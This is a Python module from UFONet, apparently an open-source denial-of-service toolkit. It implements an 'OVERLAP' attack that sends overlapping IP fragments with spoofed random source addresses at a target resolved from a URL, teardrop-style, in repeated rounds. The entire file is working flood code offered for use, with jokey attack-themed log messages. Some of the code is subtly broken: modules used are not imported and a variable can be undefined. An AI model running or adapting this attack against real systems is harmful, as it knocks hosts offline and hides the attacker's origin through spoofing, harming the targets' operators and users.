#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet IP FRAGMENTATION (by overlapping) flooder (OVERLAP)
def randIP():
    ip = ".".join(map(str, (random.randint(0,255)for _ in range(4))))
    return ip

def randInt():
    x = random.randint(1,65535) # TCP ports
    return x

def overlapize(ip, sport, rounds):
    n=0
    try:
        for x in range (0,int(rounds)):
            n=n+1
            s_zombie_port = randInt() 
            IP_p = IP()
            IP_p.src = randIP()
            try:
                IP_p.dst = ip
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [OVERLAP] Imposible to resolve IP from 'target' -> [Aborting!]\n")
                break
            try:
                payload="A"*15
                overlap="B"*9 # overlap size
                send(IP(src=IP_p.src, dst=IP_p.dst, id=12345, flags=0x1, frag=0)/payload, verbose=0)
                send(IP(src=IP_p.src, dst=IP_p.dst, id=12345, flags=0x0, frag=1)/overlap, verbose=0) # teardrop frag
                print("[Info] [AI] [OVERLAP] Firing 'deuterium gravitons' ["+str(n)+"] -> [OVERLAPPING!]")
                time.sleep(1) # sleep time required for balanced sucess
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [OVERLAP] Failed to engage with 'deuterium gravitons' ["+str(n)+"]")
    except Exception:  # was: bare except
        print("[Error] [AI] [OVERLAP] Failing to engage... -> Is still target online? -> [Checking!]")

class OVERLAP(object):
    def attacking(self, target, rounds):
        print("[Info] [AI] 'IP OVERLAPPING' (OVERLAPGER) is ready to fire: [" , rounds, "deuterium gravitons ]")
        if target.startswith('http://'):
            target = target.replace('http://','')
            sport = 80
        elif target.startswith('https://'):
            target = target.replace('https://','')
            sport = 443
        try:
            ip = socket.gethostbyname(target)
        except (OSError, socket.error, ssl.SSLError):
            try:
                import dns.resolver
                r = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                url = urlparse(target)
                a = r.resolve(url.netloc, "A") # A record
                for rd in a:
                    ip = str(rd)
            except Exception:  # was: bare except
                ip = target
        if ip == "127.0.0.1" or ip == "localhost":
            print("[Info] [AI] [OVERLAP] Sending message '1/0 %====D 2 Ur ;-0' to 'localhost' -> [OK!]\n")
            return
        overlapize(ip, sport, rounds) # attack with OVERLAP using threading
